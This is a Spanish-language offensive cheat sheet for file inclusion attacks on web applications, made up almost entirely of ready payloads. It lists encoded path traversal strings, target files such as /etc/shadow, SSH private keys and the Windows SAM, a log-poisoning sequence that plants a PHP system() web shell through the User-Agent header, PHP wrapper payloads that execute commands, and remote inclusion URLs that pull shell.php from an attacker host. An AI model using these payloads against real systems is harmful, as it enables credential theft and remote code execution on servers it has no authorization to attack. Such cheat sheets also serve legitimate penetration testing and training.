# 📂 LFI/RFI — File Inclusion

**Tags:** lfi, rfi, file-inclusion, traversal, web

---

## LFI — Path Traversal Básico

```
../../../etc/passwd
....//....//....//etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
/etc/passwd%00          (null byte — PHP < 5.3)
```

## Archivos Objetivo — Linux

```
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/proc/self/environ
/proc/self/cmdline
/proc/net/tcp
/var/log/apache2/access.log  (log poisoning)
/var/log/nginx/access.log
/var/log/auth.log
/home/USER/.ssh/id_rsa
/home/USER/.bash_history
/root/.ssh/id_rsa
/var/www/html/config.php
```

## Archivos Objetivo — Windows

```
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\Windows\System32\config\SAM
C:\Users\Administrator\Desktop\root.txt
C:\inetpub\logs\LogFiles\W3SVC1\
C:\xampp\apache\logs\access.log
C:\wamp\logs\access.log
```

## Log Poisoning → RCE

```bash
# 1. Envenenar log de Apache
curl -s http://TARGET/ -H "User-Agent: <?php system(\$_GET['cmd']); ?>"

# 2. Incluir el log
http://TARGET/vuln.php?page=/var/log/apache2/access.log&cmd=id
```

## PHP Wrappers

```
# Ver código fuente PHP (base64)
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=config.php

# Ejecutar código
data://text/plain,<?php system('id')?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+

# Input stream
php://input  [POST: <?php system('id');?>]
```

## RFI — Remote File Inclusion

```
http://TARGET/vuln.php?page=http://ATTACKER/shell.php
http://TARGET/vuln.php?page=http://ATTACKER/shell.php%00
http://TARGET/vuln.php?page=\\ATTACKER\shell.php   (Windows SMB)
```

## Herramientas

- `ffuf -u "URL?page=FUZZ" -w LFI-Jhaddix.txt` — Automático
- `kadimus` — LFI exploit framework
- `lfimap` — LFI mapper automatizado

## Referencias

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion
- https://highon.coffee/blog/lfi-cheat-sheet/
